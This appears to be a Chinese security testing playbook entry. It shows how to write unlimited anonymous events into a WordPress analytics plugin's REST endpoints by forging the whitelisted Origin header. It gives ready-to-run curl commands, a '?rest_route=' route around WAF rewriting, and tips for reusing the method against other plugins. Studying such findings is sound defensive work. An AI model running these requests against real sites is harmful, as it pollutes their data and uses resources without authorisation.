# WordPress 自定义埋点 REST：可伪造 Origin 作为唯一门控 → 匿名无限写入

## 前置
- 目标为 WordPress 站点，装有自研/第三方埋点插件，注册了自定义 REST 命名空间（本例 `ac-site/v1`、`ac-tracker/v1`）。
- 零账号、零 Cookie、零 Nonce、零 Token。
- 需要知道一个被接受的白名单 Origin（从前端页面 JS / 埋点请求里现取，通常是站点自己的域名或其品牌域）。
- 通道：`curl -sk --noproxy '*'` 直连；串行 ≥1.5s；仅少量点值验证，不做批量灌库。

## 复现
```bash
H='https://<wordpress-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
J='Content-Type: application/json'
O='Origin: https://<白名单domain>'
SID=$(python3 -c 'import uuid;print(uuid.uuid4())')

# ① 阴性基线：不带 Origin → 403 forbidden_origin（证明门控确实存在且只认这个头）
curl -sk --noproxy '*' -A "$UA" -D - -o /dev/null -X POST "$H/wp-json/ac-site/v1/e" \
  -H "$J" -d "{\"session_id\":\"$SID\",\"event_name\":\"pageview\",\"page_url\":\"$H/\"}"
#   期望 403 {"error":"forbidden_origin"}

# ② 主判据：带白名单 Origin → 200 且返回自增 id
curl -sk --noproxy '*' -A "$UA" -X POST "$H/wp-json/ac-site/v1/e" -H "$J" -H "$O" \
  -d "{\"session_id\":\"$SID\",\"event_name\":\"pageview\",\"page_url\":\"$H/pricing\",\"referrer\":\"$H/\"}"
#   期望 200 {"ok":true,"id":547032}

# ③ 写入落库自证：紧接第二发（同 Origin、换 session_id），id 必须 +1
curl -sk --noproxy '*' -A "$UA" -X POST "$H/wp-json/ac-site/v1/e" -H "$J" -H "$O" \
  -d "{\"session_id\":\"$(python3 -c 'import uuid;print(uuid.uuid4())')\",\"event_name\":\"click\",\"page_url\":\"$H/\"}"
#   期望 200 {"ok":true,"id":547033}  ← AUTO_INCREMENT 递增 = 真实 INSERT

# ④ 第二命名空间同型（同一门控实现）
curl -sk --noproxy '*' -A "$UA" -X POST "$H/wp-json/ac-tracker/v1/event" -H "$J" -H "$O" \
  -d "{\"session_id\":\"$(python3 -c 'import uuid;print(uuid.uuid4())')\",\"event_name\":\"pageview\",\"page_url\":\"$H/\"}"
#   期望 200 {"ok":true,"id":547034}

# ⑤ 参数校验对照组（说明只缺"身份/来源"校验，不缺格式校验）
#   session_id 非 UUID → 400 invalid_session_id
#   event_name 不在白名单 → 400 event_not_allowed
```

## 判据
- **命中**：不带 Origin → 403；带一个**自己伪造的** Origin 头 → 200 `{"ok":true,"id":<自增>}`；连续两次 id 严格 +1。
- **必须做 id 递增自证**：`id` 是数据库 `AUTO_INCREMENT` 主键，连续 +1 是"真实 INSERT 落库"的硬证据；仅凭 200 可能是空返回。
- **可伪造性自证**：Origin 是客户端可任意设置的请求头，服务端不做签名/令牌/来源 IP 对齐 → 任何匿名者都能带。
- **边界**：查询参数校验（UUID 格式、event 白名单）确实生效 → 本缺陷是"来源与身份校验缺失"，不是注入；URL 字段是否落库回显要看站点，不能默认存储型 XSS。

## 影响
- 匿名者可无限次写入任意 `session_id` / 事件名 / 页面路径 → 埋点与统计库被污染（可伪造流量、刷高转化、稀释真实数据、影响运营与投放决策）；写入量无上限即为资源消耗面。
- 定级 medium（业务数据完整性受损，无直接数据读取/接管）。

## 常见假阴性 / 坑
1. 不带 Origin（或带错域）恒 403 → 会误判"接口有鉴权"；必须从页面 JS 里现取真实白名单 Origin。
2. 走 `/wp-json/` 被 WAF/CDN 改写时改用 `/?rest_route=/ac-site/v1/e` 形态（WordPress 经典旁路）。
3. 只看第一次 200 不看 id：无 id 递增就无法证明是真落库（很多插件会 200 但丢弃）。
4. 用同一个 `session_id` 重复发：部分插件按 session 去重，会看起来"没写进去"；每次换新 UUID。
5. 用 POST 但漏 `Content-Type: application/json`：WordPress 会按 form 解析，返回 400 `rest_invalid_param`，误判为不存在。
6. 命名空间探测：GET `/wp-json/` 拉全量路由表，找自定义命名空间（本例 `ac-site/v1`、`ac-tracker/v1`），不要猜。

## 横向复用
- 任何 WordPress 自定义埋点/统计插件都优先做这套四步：无 Origin 负控 → 伪造 Origin 正控 → id 自增 → 参数校验对照。
- 同类模式在自研 Next.js 站也常见（仅校验 Origin/Referer 头的"软同源"）。